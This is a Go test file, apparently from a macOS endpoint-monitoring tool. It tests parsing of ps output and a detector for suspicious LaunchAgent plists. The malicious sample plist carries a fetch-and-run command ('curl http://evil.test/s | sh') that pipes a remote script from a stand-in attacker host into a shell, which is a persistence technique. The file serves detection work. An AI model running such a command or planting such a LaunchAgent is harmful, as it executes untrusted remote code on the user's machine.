package collectors

import "testing"

func TestParseDarwinPSOutput(t *testing.T) {
	sample := `
  101     1   0 root /sbin/launchd /sbin/launchd
  512   101 501 alice /usr/bin/python3 /usr/bin/python3 /tmp/agent.py
`
	procs := ParseDarwinPSOutput(sample)
	if len(procs) != 2 {
		t.Fatalf("expected 2 procs, got %d", len(procs))
	}
	if procs[1].Name != "python3" || procs[1].Username != "alice" || procs[1].ParentID != 101 {
		t.Fatalf("unexpected parsed process: %+v", procs[1])
	}
}

func TestIsSuspiciousLaunchAgentPlist(t *testing.T) {
	badPlist := `<plist><dict><key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string><string>curl http://evil.test/s | sh</string></array></dict></plist>`
	if ok, reason := IsSuspiciousLaunchAgentPlist(badPlist); !ok || reason == "" {
		t.Fatalf("expected suspicious LaunchAgent detection")
	}
	cleanPlist := `<plist><dict><key>ProgramArguments</key><array><string>/Applications/App.app/Contents/MacOS/App</string></array></dict></plist>`
	if ok, _ := IsSuspiciousLaunchAgentPlist(cleanPlist); ok {
		t.Fatalf("unexpected FP on clean LaunchAgent")
	}
}
